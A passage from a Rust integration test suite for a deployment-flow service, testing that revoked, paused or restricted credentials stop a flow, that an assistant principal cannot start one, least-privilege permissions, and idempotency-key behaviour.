    sqlx::query("DELETE FROM p_deploy_flow.pending_values WHERE flow_id = $1")
        .bind(&flow)
        .execute(pool)
        .await
        .unwrap();
    let failed = settle_flow(&app, &mut erin, &flow).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    assert_eq!(
        step_of(&failed, "ensure_connection")["state"],
        "reused",
        "{failed}"
    );
    // The connection goes (a binding the mirror may still hold for the app undo removed is
    // waited out).
    let mut removed = None;
    for _ in 0..super::looks(250) {
        let (status, gone) = erin
            .call(
                Method::DELETE,
                &format!("/v1/sources/connections/{first}"),
                None,
            )
            .await;
        if status.is_success() {
            removed = Some(gone);
            break;
        }
        assert!(
            gone.to_string().contains("connection-in-use"),
            "{status} {gone}"
        );
        tokio::time::sleep(std::time::Duration::from_millis(250)).await;
    }
    assert!(removed.is_some(), "the connection could not be removed");
    let (status, retried) = create(
        &mut erin,
        json!({ "flow": flow, "values": { "SECRET": "n2-value" } }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{retried}");
    let ended = settle_flow(&app, &mut erin, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    let now = &step_of(&ended, "ensure_connection")["object"];
    assert!(
        now.as_str().is_some_and(|id| id != first),
        "the retry resolved the connection again: {ended}"
    );
}

/// The assistant's principal carries no session a flow could be tied to, so `deploy-flow.create`
/// refuses it and the person confirms the create themselves; the assistant is not offered the
/// action at all (`values` is write-only, as a credential is). The control: the same create from
/// Alice's session starts the flow.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_assistant_cannot_create_a_flow() {
    let Some(app) = app().await else { return };
    let (mut alice, ws) = owner(&app, "dfl-n3").await;
    let target = target_of(&mut alice, "dfl-n3").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-n3");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let body = json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] });
    let account = account_id(&mut alice).await;
    let cx = ever_one_plugin_api::ActionContext {
        principal: Principal::Assistant {
            on_behalf_of: account.parse().unwrap(),
            team_sso: false,
        },
        workspace: ws,
    };
    let state = &app.assembled.state;
    let refused = ever_one_plugin_api::invoke(
        &state.actions,
        &state.tenancy,
        &cx,
        "deploy-flow.create",
        body.clone(),
    )
    .await;
    match refused {
        Err(OneError::Forbidden(why)) => {
            assert!(why.contains("confirm the create yourself"), "{why}");
        }
        other => panic!("the assistant's create: {other:?}"),
    }
    let (_, got) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(got["status"], "planned", "nothing started: {got}");
    let action = state.actions.get("deploy-flow.create").unwrap();
    assert!(
        ever_one_plugin_api::schema::has_write_only(&action.input_schema()),
        "the assistant is never offered the create"
    );
    let (status, started) = create(&mut alice, body, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "the control: {started}");
}

/// The key that created a flow (then, for a second flow, the session) ends while the flow's
/// `project` step runs (the step waits on its request key, which the test holds after the step's
/// own check passed). The project is made; the NEXT step is refused with the reason on it; the flow
/// fails; and `undo` takes the project back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_credential_that_ends_mid_flow_stops_the_next_step_and_undoes() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-n5").await;
    let target = target_of(&mut alice, "dfl-n5").await;
    let alice_id = account_id(&mut alice).await;
    let express = load("express-api", Visibility::Public);
    let (mut robot, key) = key_client(&app, &mut alice, &[]).await;
    let mut dana = super::join(&app, &mut alice, &unique("dfl-n5-dana"), "admin").await;
    let dana_id = account_id(&mut dana).await;
    for case in ["key", "session"] {
        let (client, caller, why) = if case == "key" {
            (&mut robot, &alice_id, "API key")
        } else {
            (&mut dana, &dana_id, "session")
        };
        let project = project_name("dfl-n5");
        let planned = plan(
            client,
            json!({ "repository": express, "target": target, "project": project }),
        )
        .await;
        let flow = planned["flow"].as_str().unwrap().to_owned();
        let (status, started) = create(
            client,
            json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::ACCEPTED, "{case}: {started}");
        let seq = seq_of(&planned, "create_project");
        let (hold, pid) = stall_key(
            pool,
            "p_projects.request_keys",
            ws,
            caller,
            &format!("{flow}:1:{seq}"),
        )
        .await;
        let run = run_in_background(&app, &flow);
        until_blocked(pool, pid, 1).await;
        if case == "key" {
            let (status, _) = alice
                .call(Method::DELETE, &format!("/v1/account/api-keys/{key}"), None)
                .await;
            assert!(status.is_success(), "{status}");
        } else {
            let (status, _) = dana.call(Method::POST, "/v1/auth/sign-out", None).await;
            assert!(status.is_success(), "{status}");
        }
        hold.rollback().await.unwrap();
        run.await.unwrap();
        let (status, steps) = drive(&app, &flow).await;
        assert_eq!(status, "failed", "{case}: {steps:?}");
        assert_eq!(
            step_in(&steps, "create_project")["state"],
            "undone",
            "{case}: the project step made it, then undo took it back: {steps:?}"
        );
        let refused = steps
            .iter()
            .find(|s| s["state"] == "failed")
            .unwrap_or_else(|| panic!("{case}: no step was refused: {steps:?}"));
        assert!(
            refused["seq"].as_i64().is_some_and(|s| s > seq),
            "{case}: the next step was refused: {steps:?}"
        );
        assert!(
            refused["error"].as_str().is_some_and(|e| e.contains(why)),
            "{case}: {refused}"
        );
        assert_eq!(live_projects(pool, ws, &project).await, 0, "{case}");
    }
}

/// A session whose account is deleted is not live, also when the deletion left the session row
/// (here only the account row is marked deleted): the flow stops at its next step and leaves
/// nothing. The control: Alice's own flow, by a live account, runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_deleted_accounts_session_is_not_live() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-nit1").await;
    let target = target_of(&mut alice, "dfl-nit1").await;
    let express = load("express-api", Visibility::Public);
    let mut erin = super::join(&app, &mut alice, &unique("dfl-nit1-erin"), "admin").await;
    let erin_id = account_id(&mut erin).await;
    let project = project_name("dfl-nit1");
    let flow = start_flow(&mut erin, &express, &target, &project).await;
    sqlx::query("UPDATE one_accounts SET deleted_at = now() WHERE id = $1")
        .bind(&erin_id)
        .execute(pool)
        .await
        .unwrap();
    let (status, steps) = drive(&app, &flow).await;
    assert_eq!(status, "failed", "{steps:?}");
    assert!(
        steps.iter().any(|s| s["state"] == "failed"
            && s["error"].as_str().is_some_and(|e| e.contains("session"))),
        "{steps:?}"
    );
    assert_eq!(live_projects(pool, ws, &project).await, 0, "{steps:?}");
    let control = start_flow(&mut alice, &express, &target, &project_name("dfl-nit1c")).await;
    let ended = settle_flow(&app, &mut alice, &control).await;
    assert_eq!(ended["status"], "succeeded", "the control: {ended}");
}

/// A flow created from a session that meets the team's sign-in requirement through a proof (a
/// step-up; the test writes the rows a step-up and the team's enforcement write) stops when that
/// proof ends, as the session's own requests are then refused. The control: while the proof lasts,
/// the same session's flow runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_flow_stops_when_the_sign_in_proof_it_relied_on_ends() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-nit2").await;
    let target = target_of(&mut alice, "dfl-nit2").await;
    let express = load("express-api", Visibility::Public);
    let account = account_id(&mut alice).await;
    let method = format!("sso:dfl-nit2-{}", ulid::Ulid::new());
    let session: String = sqlx::query_scalar(
        "SELECT id FROM one_sessions WHERE account_id = $1 AND revoked_at IS NULL
          ORDER BY created_at DESC LIMIT 1",
    )
    .bind(&account)
    .fetch_one(pool)
    .await
    .unwrap();
    sqlx::query(
        "INSERT INTO one_session_proofs (session_id, method, expires_at)
         VALUES ($1, $2, now() + interval '1 hour')",
    )
    .bind(&session)
    .bind(&method)
    .execute(pool)
    .await
    .unwrap();
    sqlx::query("UPDATE one_workspaces SET sso_provider = $2 WHERE id = $1")
        .bind(ws.to_string())
        .bind(&method)
        .execute(pool)
        .await
        .unwrap();
    // The control: the proof lasts.
    let kept = start_flow(&mut alice, &express, &target, &project_name("dfl-nit2c")).await;
    let ended = settle_flow(&app, &mut alice, &kept).await;
    assert_eq!(ended["status"], "succeeded", "the control: {ended}");
    // The proof ends after the create.
    let project = project_name("dfl-nit2");
    let flow = start_flow(&mut alice, &express, &target, &project).await;
    sqlx::query(
        "UPDATE one_session_proofs SET expires_at = now() - interval '1 minute'
          WHERE session_id = $1 AND method = $2",
    )
    .bind(&session)
    .bind(&method)
    .execute(pool)
    .await
    .unwrap();
    let (status, steps) = drive(&app, &flow).await;
    assert_eq!(status, "failed", "{steps:?}");
    assert_eq!(live_projects(pool, ws, &project).await, 0, "{steps:?}");
}

/// The bounded principal holds only what the plan's operations and the program's own reads need,
/// within the creator's role. An owner's flow holds `projects:create`, `resources:write`,
/// `deployments:create`, `compute:read` (placement on the target) and `resources:delete` (`undo`
/// clears its database's protection), but not `secrets:manage` or `audit:read`, which the owner
/// holds and nothing in the flow needs. The control: the narrowed flow runs to its end (and `undo`
/// as the narrowed run takes everything back in
/// `a_failure_before_the_deploy_leaves_nothing_and_a_failed_deploy_is_retried`).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_flow_holds_only_what_its_plan_needs() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-nit3").await;
    let target = target_of(&mut alice, "dfl-nit3").await;
    let express = load("express-api", Visibility::Public);
    let flow = start_flow(&mut alice, &express, &target, &project_name("dfl-nit3")).await;
    let (_, principal, _, _) = flow_row(pool, &flow).await;
    let held: Vec<&str> = principal["permissions"]
        .as_array()
        .unwrap_or_else(|| panic!("{principal}"))
        .iter()
        .filter_map(Value::as_str)
        .collect();
    for needed in [
        "projects:create",
        "resources:write",
        "deployments:create",
        "compute:read",
        "resources:delete",
    ] {
        assert!(held.contains(&needed), "{needed}: {held:?}");
    }
    for unneeded in ["secrets:manage", "audit:read"] {
        assert!(!held.contains(&unneeded), "{unneeded}: {held:?}");
    }
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "the control: {ended}");
}

/// A client's retry of `resources.environments.create` that overlaps a slow first call with the
/// same key answers the first call's environment, also when the first call commits between the
/// retry's key lookup and its name check. The test holds the first call at its key, and the retry
/// at its project's built-in environments (one is taken away, and the test holds an uncommitted row
/// in its place). The control: another key for the same name is still `name-taken`.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_retry_overlapping_a_slow_environment_create_answers_its_environment() {
    let Some(app) = app().await else { return };
    let _turn = TABLE_LOCKS.lock().await;
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-nit5").await;
    let caller = account_id(&mut alice).await;
    let (robot, _) = key_client(&app, &mut alice, &[]).await;
    let slug = project_name("dfl-nit5");
    let (status, made) = alice
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": slug, "kind": "app" })),
        )
        .await;
    assert!(status.is_success(), "{made}");
    let project: String = sqlx::query_scalar(
        "SELECT id FROM p_projects.projects WHERE workspace_id = $1 AND slug = $2",
    )
    .bind(ws.to_string())
    .bind(&slug)
    .fetch_one(pool)
    .await
    .unwrap();
    let body = json!({ "project": slug, "name": "staging", "request_key": "nit5-env" });
    // The first call, held at its key (after its name check).
    let (key_hold, key_pid) =
        stall_key(pool, "p_resources.request_keys", ws, &caller, "nit5-env").await;
    let first_body = body.clone();
    let first = tokio::spawn(async move {
        let answer = alice
            .call(Method::POST, "/v1/resources/environments", Some(first_body))
            .await;
        (alice, answer)
    });
    until_blocked(pool, key_pid, 1).await;
    // The retry, held while it makes its project's built-ins again (after its key lookup).
    sqlx::query(
        "UPDATE p_resources.environments SET deleted_at = now()
          WHERE project_id = $1 AND name = 'development' AND deleted_at IS NULL",
    )
    .bind(&project)
    .execute(pool)
    .await
    .unwrap();
    let (mut builtin, builtin_pid) = holder(pool).await;
    sqlx::query(
        "INSERT INTO p_resources.environments (id, workspace_id, project_id, name, kind)
         VALUES ($1, $2, $3, 'development', 'development')",
    )
    .bind(format!("env_NIT5{}", ulid::Ulid::new()))
    .bind(ws.to_string())
    .bind(&project)
    .execute(&mut *builtin)
    .await
    .unwrap();
    let mut robot = robot;
    let second_body = body.clone();
    let second = tokio::spawn(async move {
        let answer = robot
            .call(
                Method::POST,
                "/v1/resources/environments",
                Some(second_body),
            )
            .await;
        (robot, answer)
    });
    until_blocked(pool, builtin_pid, 1).await;
    // The first call commits; then the retry goes on to its name check.
    key_hold.rollback().await.unwrap();
    // Bounded: a call that never answers fails the test, which lets go of `builtin`, rather than
    // holding every other test's environments behind it.
    let answer_within = std::time::Duration::from_secs(90);
    let (mut alice, (s1, one)) = tokio::time::timeout(answer_within, first)
        .await
        .expect("the first call answers")
        .unwrap();
    builtin.rollback().await.unwrap();
    let (_, (s2, two)) = tokio::time::timeout(answer_within, second)
        .await
        .expect("the retry answers")
        .unwrap();
    let first_id = id_of(s1, &one);
    assert_eq!(
        id_of(s2, &two),
        first_id,
        "the retry answers the first call's"
    );
    let mut other = body.clone();
    other["request_key"] = json!("nit5-other");
    let (status, taken) = alice
        .call(Method::POST, "/v1/resources/environments", Some(other))
        .await;
    assert_eq!(status, StatusCode::CONFLICT, "the control: {taken}");
    assert!(taken.to_string().contains("name-taken"), "{taken}");
}

// ── Paused keys, the program's own needs and idempotency keys ───────────────

/// The key that created a flow is paused (then, for a second flow, another key is restricted to
/// some scopes) while the flow's `project` step runs. A paused key's own requests answer 401
/// `key_paused`, and a restricted key may not act on the whole workspace (H23 decision 15), so the
/// flow's NEXT step is refused with a reason that names the pause or the restriction; the flow
/// fails; and `undo` takes the project back. No route changes a key's `restrict` after it is issued
/// today, so the second case writes the column as such a route would.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_paused_or_restricted_key_stops_its_flow_at_the_next_step() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-p1").await;
    let target = target_of(&mut alice, "dfl-p1").await;
    let alice_id = account_id(&mut alice).await;
    let express = load("express-api", Visibility::Public);
    for (case, why) in [("pause", "paused"), ("restrict", "restricted")] {
        let (mut robot, key) = key_client(&app, &mut alice, &[]).await;
        let project = project_name("dfl-p1");
        let planned = plan(
            &mut robot,
            json!({ "repository": express, "target": target, "project": project }),
        )
        .await;
        let flow = planned["flow"].as_str().unwrap().to_owned();
        let (status, started) = create(
            &mut robot,
            json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::ACCEPTED, "{case}: {started}");
        let seq = seq_of(&planned, "create_project");
        let (hold, pid) = stall_key(
            pool,
            "p_projects.request_keys",
            ws,
            &alice_id,
            &format!("{flow}:1:{seq}"),
        )
        .await;
        let run = run_in_background(&app, &flow);
        until_blocked(pool, pid, 1).await;
        if case == "pause" {
            let (status, body) = alice
                .call(
                    Method::POST,
                    &format!("/v1/account/api-keys/{key}:pause"),
                    None,
                )
                .await;
            assert!(status.is_success(), "{status} {body}");
            let (status, body) = robot.call(Method::GET, "/v1/deploy-flow/flows", None).await;
            assert_eq!(
                status,
                StatusCode::UNAUTHORIZED,
                "the key is paused: {body}"
            );
        } else {
            sqlx::query("UPDATE one_api_keys SET restrict = $2 WHERE id = $1")
                .bind(&key)
                .bind(json!([{ "project": "prj_elsewhere" }]))
                .execute(pool)
                .await
                .unwrap();
        }
        hold.rollback().await.unwrap();
        run.await.unwrap();
        let (status, steps) = drive(&app, &flow).await;
        assert_eq!(status, "failed", "{case}: {steps:?}");
        assert_eq!(
            step_in(&steps, "create_project")["state"],
            "undone",
            "{case}: the project step made it, then undo took it back: {steps:?}"
        );
        let refused = steps
            .iter()
            .find(|s| s["state"] == "failed")
            .unwrap_or_else(|| panic!("{case}: no step was refused: {steps:?}"));
        assert!(
            refused["seq"].as_i64().is_some_and(|s| s > seq),
            "{case}: the next step was refused: {steps:?}"
        );
        assert!(
            refused["error"].as_str().is_some_and(|e| e.contains(why)),
            "{case}: the reason names it: {refused}"
        );
        assert_eq!(live_projects(pool, ws, &project).await, 0, "{case}");
    }
}

/// The permission tokens the operations of `planned` need (those it runs, not those it reuses).
fn operation_permissions(planned: &Value) -> Vec<String> {
    let mut out: Vec<String> = planned["operations"]
        .as_array()
        .unwrap_or_else(|| panic!("{planned}"))
        .iter()
        .filter(|o| o["reuse"] != true)
        .filter_map(|o| o["permission"].as_str().map(str::to_owned))
        .collect();
    out.sort();
    out.dedup();
    out
}

/// The subjects of `planned`'s `permission.missing` findings.
fn missing_permissions(planned: &Value) -> Vec<String> {
    planned["findings"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|f| f["code"] == "permission.missing")
        .map(|f| f["subject"].as_str().unwrap_or_default().to_owned())
        .collect()
}

/// The plan checks what the flow's program needs itself, beside its operations' permissions,
/// against the person who asks, and answers a blocker that names the missing token: a key that
/// holds every operation's permission but not `programs:read` (which `undo` reads, to keep what
/// others deploy) or not `compute:read` (which placement on the target checks) is refused at plan
/// time instead of failing later. The control: a key that holds both plans with no blocker, and its
/// flow runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_plan_blocks_on_what_the_flows_program_needs_itself() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-r3n1").await;
    let target = target_of(&mut alice, "dfl-r3n1").await;
    let express = load("express-api", Visibility::Public);
    let choices =
        |project: &str| json!({ "repository": express, "target": target, "project": project });
    let reference = plan(&mut alice, choices(&project_name("dfl-r3n1"))).await;
    let mut scopes = operation_permissions(&reference);
    for token in [
        "deploy-flow:read",
        "deploy-flow:create",
        "sources:read",
        "resources:read",
        "programs:read",
        "compute:read",
    ] {
        scopes.push(token.to_owned());
    }
    scopes.sort();
    scopes.dedup();
    for lacking in ["programs:read", "compute:read"] {
        let held: Vec<&str> = scopes
            .iter()
            .map(String::as_str)
            .filter(|s| *s != lacking)
            .collect();
        let (mut narrow, _) = key_client(&app, &mut alice, &held).await;
        let planned = plan(&mut narrow, choices(&project_name("dfl-r3n1"))).await;
        let missing = missing_permissions(&planned);
        assert_eq!(missing.len(), 1, "{lacking}: {missing:?} {planned}");
        assert!(missing[0].contains(lacking), "{lacking}: {missing:?}");
        assert_eq!(planned["blocked"], true, "{lacking}: {planned}");
    }
    let held: Vec<&str> = scopes.iter().map(String::as_str).collect();
    let (mut enough, _) = key_client(&app, &mut alice, &held).await;
    let project = project_name("dfl-r3n1");
    let planned = plan(&mut enough, choices(&project)).await;
    assert_eq!(
        missing_permissions(&planned),
        Vec::<String>::new(),
        "the control: {planned}"
    );
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let (status, started) = create(
        &mut enough,
        json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "the control: {started}");
    let ended = settle_flow(&app, &mut enough, &flow).await;
    assert_eq!(ended["status"], "succeeded", "the control: {ended}");
}

/// An idempotency key is its caller's own, as request keys are. Bob sends the key Alice used for
/// her create with a create of his own: he gets his own flow. The controls: Alice's key with
/// another request of hers is still 409 `idempotency_mismatch`, and the same request again answers
/// her flow. The 409 names the flow the key answers, the caller's own: Alice's names hers, Bob's
/// (his key with another request of his) names his, never hers.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_idempotency_key_is_its_callers_own() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-r3n5").await;
    let target = target_of(&mut alice, "dfl-r3n5").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-r3n5-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let key = format!("idem-{}", project_name("r3n5"));
    let start =
        |project: &str| json!({ "repository": express, "target": target, "project": project });
    let alices = project_name("dfl-r3n5a");
    let planned = plan(&mut alice, start(&alices)).await;
    let mine =
        json!({ "flow": planned["flow"], "project": alices, "plan_hash": planned["plan_hash"] });
    let (status, first) = create(&mut alice, mine.clone(), Some(&key)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{first}");
    let bobs = project_name("dfl-r3n5b");
    let planned = plan(&mut bob, start(&bobs)).await;
    let theirs =
        json!({ "flow": planned["flow"], "project": bobs, "plan_hash": planned["plan_hash"] });
    let (status, his) = create(&mut bob, theirs, Some(&key)).await;
    assert_eq!(
        status,
        StatusCode::ACCEPTED,
        "another caller's key is his own: {his}"
    );
    assert_eq!(his["flow"], planned["flow"], "{his}");
    assert_ne!(his["flow"], first["flow"]);
    // The list by key answers each caller the flow their own key made (an import that lost its
    // create's answer asks it), never another's; a key nobody used lists nothing, and a key with a
    // cursor is refused.
    let by_key = |key: &str| format!("/v1/deploy-flow/flows?idempotency_key={key}");
    for (who, client, own) in [("alice", &mut alice, &first), ("bob", &mut bob, &his)] {
        let (status, listed) = client.call(Method::GET, &by_key(&key), None).await;
        assert_eq!(status, StatusCode::OK, "{who}: {listed}");
        let ids: Vec<&Value> = listed["flows"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| &f["id"])
            .collect();
        assert_eq!(ids, [&own["flow"]], "{who}'s own flow only: {listed}");
        assert_eq!(listed["next"], Value::Null);
    }
    let (status, none) = alice.call(Method::GET, &by_key("never-used"), None).await;
    assert_eq!(status, StatusCode::OK, "{none}");
    assert_eq!(none["flows"], json!([]), "{none}");
    let (status, _) = alice
        .call(
            Method::GET,
            &format!("{}&cursor={}", by_key(&key), text_of(&first["flow"])),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    let other = project_name("dfl-r3n5c");
    let planned = plan(&mut alice, start(&other)).await;
    let (status, refused) = create(
        &mut alice,
        json!({ "flow": planned["flow"], "project": other, "plan_hash": planned["plan_hash"] }),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "the control: {refused}");
    assert_eq!(refused["reason"], "idempotency_mismatch", "{refused}");
    assert_eq!(refused["flow"], first["flow"], "her own flow: {refused}");
    assert_eq!(
        refused["poll"],
        format!("/v1/deploy-flow/flows/{}", text_of(&first["flow"]))
    );
    assert_eq!(
        refused["same_request"], false,
        "another project is another request: {refused}"
    );
    // The same request again through a new detection (a second run of one command): the 409 says it
    // is the same request (its repository, target and choices).
    let planned = plan(&mut alice, start(&alices)).await;
    let (status, same) = create(
        &mut alice,
        json!({ "flow": planned["flow"], "project": alices, "plan_hash": planned["plan_hash"] }),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{same}");
    assert_eq!(same["flow"], first["flow"], "{same}");
    assert_eq!(same["same_request"], true, "{same}");
    let (status, again) = create(&mut alice, mine, Some(&key)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "the control: {again}");
    assert_eq!(again["flow"], first["flow"], "{again}");
    let another = project_name("dfl-r3n5d");
    let planned = plan(&mut bob, start(&another)).await;
    let (status, refused) = create(
        &mut bob,
        json!({ "flow": planned["flow"], "project": another, "plan_hash": planned["plan_hash"] }),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{refused}");
    assert_eq!(refused["flow"], his["flow"], "his own flow: {refused}");
    assert_eq!(refused["same_request"], false, "{refused}");
    assert!(
        !refused.to_string().contains(text_of(&first["flow"])),
        "never another caller's flow: {refused}"
    );
}

/// `fake:owner/name` names the provider, never its instance. A flow read anonymously (the
/// provider's own instance) answers the same request run again (the control). Once the workspace
/// connects a self-managed instance of that provider (a token connection with its own address) and
/// the same `owner/name` is read through it, the run is another request (`same_request: false`); so
/// is a create that names no flow, which has not read the repository yet (the instance it would
/// read is not known).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_same_name_on_another_instance_is_another_request() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-e5").await;
    let target = target_of(&mut alice, "dfl-e5").await;
    let express = load("express-api", Visibility::Public);
    let key = format!("idem-{}", project_name("e5"));
    let project = project_name("dfl-e5");
    let start = json!({ "repository": express, "target": target, "project": project });
    let again = |planned: &Value| json!({ "flow": planned["flow"], "project": project, "plan_hash": planned["plan_hash"] });
    let planned = plan(&mut alice, start.clone()).await;
    assert_eq!(
        planned["source"]["connection"],
        Value::Null,
        "read anonymously: {planned}"
    );
    let (status, first) = create(&mut alice, again(&planned), Some(&key)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{first}");
    // The control: read anonymously again, it is the same request.
    let planned = plan(&mut alice, start.clone()).await;
    let (status, same) = create(&mut alice, again(&planned), Some(&key)).await;
    assert_eq!(status, StatusCode::CONFLICT, "{same}");
    assert_eq!(same["flow"], first["flow"], "{same}");
    assert_eq!(same["same_request"], true, "the control: {same}");
    // A self-managed instance of the same provider: the same name is read through it.
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "token",
                         "token": format!("tok-{}", ulid::Ulid::new()),
                         "base_url": "https://git.example.com" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let planned = plan(&mut alice, start.clone()).await;
    assert_eq!(planned["source"]["connection"], con["id"], "{planned}");
    let (status, other) = create(&mut alice, again(&planned), Some(&key)).await;
    assert_eq!(status, StatusCode::CONFLICT, "{other}");
    assert_eq!(other["reason"], "idempotency_mismatch", "{other}");
    assert_eq!(other["flow"], first["flow"], "{other}");
    assert_eq!(
        other["same_request"], false,
        "the same name on another instance: {other}"
    );
    // A create that names no flow has not read the repository: never the same request.
    let mut direct = start.clone();
    direct["plan_hash"] = planned["plan_hash"].clone();
    let (status, direct) = create(&mut alice, direct, Some(&key)).await;
    assert_eq!(status, StatusCode::CONFLICT, "{direct}");
    assert_eq!(direct["flow"], first["flow"], "{direct}");
    assert_eq!(direct["same_request"], false, "{direct}");
}

/// Detect fields beside a flow (they detect again; the API takes them, the command line never sends
/// them). A flow read anonymously: its create with its own `target` given again beside it asks for
/// the same input, but naming no connection it would read before the instance it reads is known, so
/// it is never the same request. A flow read through a named connection: the same create with that
/// connection beside it asks the same thing (the same request, though its body differs, so its key
/// answers the mismatch); with another `ref` beside it too, another request.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn detect_fields_beside_a_flow_are_the_same_request_only_through_a_named_connection() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-n8").await;
    let target = target_of(&mut alice, "dfl-n8").await;
    let express = load("express-api", Visibility::Public);
    let again = |planned: &Value, project: &str, beside: Value| {
        let mut body = json!({ "flow": planned["flow"], "project": project,
                               "plan_hash": planned["plan_hash"] });
        for (key, value) in beside.as_object().unwrap() {
            body[key] = value.clone();
        }
        body
    };

    // Read anonymously: its own target beside its flow, no connection named.
    let key = format!("idem-{}", project_name("n8a"));
    let project = project_name("dfl-n8a");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    assert_eq!(planned["source"]["connection"], Value::Null, "{planned}");
    let (status, first) =
        create(&mut alice, again(&planned, &project, json!({})), Some(&key)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{first}");
    let (status, beside) = create(
        &mut alice,
        again(&planned, &project, json!({ "target": target })),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{beside}");
    assert_eq!(beside["reason"], "idempotency_mismatch", "{beside}");
    assert_eq!(beside["flow"], first["flow"], "{beside}");
    assert_eq!(
        beside["same_request"], false,
        "no connection named: the instance is not known: {beside}"
    );

    // Read through a named connection.
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "token",
                         "token": format!("tok-{}", ulid::Ulid::new()),
                         "base_url": "https://git.example.com" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let key = format!("idem-{}", project_name("n8b"));
    let project = project_name("dfl-n8b");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project,
                "connection": con["id"] }),
    )
    .await;
    assert_eq!(planned["source"]["connection"], con["id"], "{planned}");
    let (status, first) =
        create(&mut alice, again(&planned, &project, json!({})), Some(&key)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{first}");
    let (status, same) = create(
        &mut alice,
        again(&planned, &project, json!({ "connection": con["id"] })),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{same}");
    assert_eq!(same["flow"], first["flow"], "{same}");
    assert_eq!(
        same["same_request"], true,
        "the connection it read through, named beside it: {same}"
    );
    let (status, other) = create(
        &mut alice,
        again(
            &planned,
            &project,
            json!({ "connection": con["id"], "ref": "release" }),
        ),
        Some(&key),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{other}");
    assert_eq!(other["flow"], first["flow"], "{other}");
    assert_eq!(
        other["same_request"], false,
        "another ref beside it: {other}"
    );
}

/// A JSON string's text.
fn text_of(value: &Value) -> &str {
    value
        .as_str()
        .unwrap_or_else(|| panic!("not a string: {value}"))
}

// ── A default placement and the permission it needs ─────────────────────────────────────────

/// A plan with no target still places what it creates, on the environment's default placement
/// (`resources.create` falls back to it), and placement checks `compute:read`. An existing project
/// whose `production` environment has a default placement someone set: a plan with no target names
/// no placement, and the flow runs to its end with the database and the app on that target (the run
/// holds `compute:read`). The control: a key with every other permission the plan asks for but not
/// `compute:read` is refused at plan time, by a blocker that names it, instead of failing at the
/// database step.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_flow_into_an_environment_with_a_default_placement_holds_compute_read() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-r4").await;
    let target = target_of(&mut alice, "dfl-r4").await;
